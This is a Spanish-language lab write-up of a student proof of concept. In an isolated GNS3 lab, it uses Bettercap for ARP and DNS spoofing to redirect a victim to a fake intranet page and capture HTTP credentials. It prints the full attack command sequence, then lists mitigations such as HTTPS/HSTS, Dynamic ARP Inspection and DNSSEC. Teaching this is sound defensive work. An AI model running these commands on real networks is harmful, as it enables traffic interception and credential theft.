# PoC: Ataque MitM con ARP y DNS Spoofing (Captura de credenciales HTTP)

En este repositorio documento una prueba de concepto (PoC) montada en un laboratorio virtual con **GNS3**. El objetivo es demostrar cómo un atacante conectado a la misma red local puede interceptar el tráfico entre un equipo y un servidor, falsificar la resolución de un dominio interno (`intranet.lab`) y capturar credenciales que viajan en texto claro por **HTTP**.

---

## 1. Información sobre la vulnerabilidad

### ¿En qué consiste y qué hace?
Este ataque combina tres fallos habituales en redes locales mal configuradas para montar un **Man-in-the-Middle (MitM)** completo:

1. **Envenenamiento ARP (*ARP Spoofing*):** El protocolo ARP no verifica quién envía las respuestas en la red local. Aprovechando esto, el atacante envía mensajes ARP falsos asociando su propia dirección MAC a las IPs de la víctima y del servidor. De este modo, ambos equipos creen que el atacante es su interlocutor y le envían todo su tráfico.
2. **Suplantación DNS (*DNS Spoofing*):** Las consultas DNS tradicionales viajan por UDP/53 sin cifrar ni firmar. Como el atacante ya está en medio de la comunicación, intercepta la petición de la víctima cuando busca `intranet.lab` y responde antes que el servidor DNS real, devolviendo la IP de la máquina atacante para redirigirla a una web falsa.
3. **Envío de datos sin cifrar por HTTP:** Al utilizar HTTP en lugar de HTTPS, toda la información del formulario de inicio de sesión viaja en texto plano dentro de la petición `POST`. Cualquier sniffer escuchando en la red puede leer el usuario y la contraseña al instante.

### Protocolos vulnerados
* **ARP (Capa 2):** Se manipulan las tablas ARP (`IP ↔ MAC`) de víctima y servidor para desviar las tramas Ethernet hacia el atacante.
* **DNS (Capa 7 - UDP/53):** Se inyecta una respuesta DNS falsa (registro `A`) que apunta `intranet.lab` hacia la IP del atacante en lugar de la del servidor legítimo.
* **HTTP (Capa 7 - TCP/80):** Se intercepta el tráfico web sin cifrar y se extraen en texto claro los parámetros enviados en el cuerpo de la petición `POST`.

---

## 2. Entorno del laboratorio y herramientas empleadas

### Esquema de red (`192.168.50.0/24`)

| Equipo | Sistema | IP | Función en la práctica | Servicios activos |
| :--- | :--- | :--- | :--- | :--- |
| **Servidor** | Alpine Linux | `192.168.50.10` | Portal y DNS legítimos | `apache2`, `dnsmasq` (`intranet.lab`) |
| **Atacante** | Kali Linux | `192.168.50.20` | Equipo MitM y web falsa | `bettercap`, `apache2`, `wireshark`, `ethtool` |
| **Víctima** | Lubuntu | `192.168.50.30` | Usuario que inicia sesión | Navegador Firefox |

### Herramientas utilizadas
* **GNS3 y VirtualBox:** Para virtualizar las máquinas y aislar la topología de red de la prueba.
* **Bettercap:** Para descubrir los equipos de la subred (`net.probe`), ejecutar el envenenamiento ARP (`arp.spoof`), falsificar las respuestas DNS (`dns.spoof`) y capturar el tráfico (`net.sniff`).
* **Apache2 y Dnsmasq:** En Alpine alojan la intranet real y resuelven el dominio `intranet.lab`; en Kali, Apache sirve la página falsa donde aterriza la víctima.
* **Wireshark:** Para analizar los paquetes a bajo nivel y comprobar tanto la respuesta DNS manipulada como la petición `HTTP POST` en texto plano.
* **ethtool:** Para desactivar el *checksum offloading* en la interfaz virtual de Kali y evitar que se descarten paquetes al reenviar tráfico.

---

## 3. Vídeo de la Prueba de Concepto (PoC)

> **[Ver vídeo de la PoC (máx. 10 min)](https://gvaedu-my.sharepoint.com/:f:/r/personal/bryguaram_alu_edu_gva_es/Documents/PoC%20Ataque%20MitM%20con%20ARP%20y%20DNS%20Spoofing?d=w6b5861e800914a01a43ce2c774e1efde&csf=1&web=1&e=tXhxel)** *(Sustituir `#` por el enlace al vídeo)*

**Resumen de lo que se muestra en el vídeo:**
1. Acceso normal desde Lubuntu a `http://intranet.lab` conectando con el servidor real de Alpine (`192.168.50.10`).
2. Lanzamiento del ataque en Kali (`192.168.50.20`) con Bettercap combinando ARP Spoofing y DNS Spoofing.
3. Redirección transparente de la víctima al portal falso y captura de usuario y contraseña en texto claro tanto en **Bettercap** como en **Wireshark**.
4. Repaso de los protocolos afectados y medidas para evitar el ataque.

---

## 4. Pasos importantes de la PoC

### Paso 1: Verificar que el servicio legítimo funciona
1. En **Alpine (`192.168.50.10`)**, comprobamos que tanto el servidor web como el DNS responden correctamente antes del ataque:
   ```sh
   wget -qO- [http://192.168.50.10](http://192.168.50.10) && nslookup intranet.lab 192.168.50.10
   ```
2. Desde **Lubuntu (`192.168.50.30`)**, abrimos Firefox, entramos en `http://intranet.lab` e iniciamos sesión para verificar el comportamiento normal.

### Paso 2: Preparar Kali y ejecutar el ataque con Bettercap
1. En **Kali (`192.168.50.20`)**, desactivamos el *offloading* de red, hacemos *ping* a ambos equipos para registrar sus MAC en la tabla ARP y levantamos el servidor Apache que aloja la página falsa:
   ```bash
   sudo ethtool -K eth0 rx off tx off gro off gso off
   ping -c 1 192.168.50.10 && ping -c 1 192.168.50.30
   sudo systemctl enable --now apache2
   ```
2. Arrancamos Bettercap en la interfaz `eth0` (`sudo bettercap -iface "eth0"`) y ejecutamos los módulos de ataque:
   ```text
   net.probe on
   set arp.spoof.fullduplex true
   set arp.spoof.targets 192.168.50.10,192.168.50.30
   arp.spoof on
   set dns.spoof.all true
   set dns.spoof.domains intranet.lab,*.intranet.lab
   set dns.spoof.address 192.168.50.20
   dns.spoof on
   set net.sniff.local true
   set net.sniff.verbose true
   set net.sniff.filter tcp port 80
   net.sniff on
   ```
   *(Nota: `net.sniff.local true` es indispensable porque el servidor Apache falso corre en local dentro de Kali).*

### Paso 3: Redirección de la víctima y captura de credenciales
1. En **Lubuntu (`192.168.50.30`)**, limpiamos la caché DNS local para forzar una nueva consulta y abrimos una ventana privada en Firefox:
   ```bash
   sudo resolvectl flush-caches
   ```
2. Entramos de nuevo en `http://intranet.lab` y enviamos el formulario con un usuario y contraseña de prueba:
   * Firefox carga la página falsa alojada en Kali (`192.168.50.20`).
   * **Bettercap** muestra directamente en consola la petición `POST` con las credenciales en texto plano.
   * En **Wireshark**, aplicando el filtro `dns.qry.name == "intranet.lab" || http.request.method == "POST"`, se observa la respuesta DNS falsa (`A 192.168.50.20`) y el contenido del formulario sin cifrar mediante **Follow → HTTP Stream**.

---

## 5. Evidencias visuales de la PoC

### Arquitectura del ataque
![Topología DNS Spoofing](capturas/01-topologia.png)

### 1. Verificación del servicio legítimo en Alpine
![Servidor legítimo Alpine](capturas/02-alpine-legitimo.png)

### 2. Lanzamiento de ARP y DNS Spoofing con Bettercap
![Ataque en Bettercap](capturas/03-bettercap-ataque.png)

### 3. Redirección de la víctima al portal falso
![Web falsa en Lubuntu](capturas/04-web-falsa.png)

### 4. Captura de credenciales en Bettercap
![Credenciales en Bettercap](capturas/05-bettercap-credenciales.png)

### 5. Análisis de paquetes y credenciales en Wireshark
![Captura en Wireshark](capturas/06-wireshark-credenciales.png)

---

## 6. Pasos para su mitigación

Para cerrar estas brechas en un entorno real es necesario aplicar protecciones en varias capas de la red:

1. **Cifrar el tráfico web con HTTPS (TLS) y HSTS:**
   * Migrar los servicios internos de HTTP a **HTTPS** cifra el contenido de las peticiones `POST`, impidiendo que un atacante en medio de la red pueda leer contraseñas aunque intercepte los paquetes.
   * Activar **HSTS (*HTTP Strict Transport Security*)** fuerza a los navegadores a usar siempre HTTPS y evita ataques de degradación de protocolo (*SSL Stripping*).
2. **Bloquear el ARP Spoofing en los switches:**
   * Habilitar **DHCP Snooping** para mantener una tabla fiable con las asignaciones válidas de `IP ↔ MAC ↔ Puerto`.
   * Activar **Dynamic ARP Inspection (DAI)** para descartar automáticamente paquetes ARP falsificados que no coincidan con esa tabla, junto con **Port Security** para limitar el número de direcciones MAC permitidas por boca de switch.
3. **Proteger las consultas DNS:**
   * Implementar **DNSSEC** en los servidores DNS para firmar criptográficamente los registros y que los clientes puedan detectar respuestas manipuladas.
   * Usar **DoH (*DNS over HTTPS*)** o **DoT (*DNS over TLS*)** para que las consultas DNS viajen cifradas.
4. **Segmentar la red y monitorizar cambios:**
   * Separar servidores y equipos de usuario en distintas **VLANs** filtradas mediante reglas de firewall.
   * Utilizar herramientas de monitorización en red (como *Arpwatch* o sistemas IDS/IPS) para detectar cambios sospechosos en las direcciones MAC asociadas a puertas de enlace o servidores críticos.
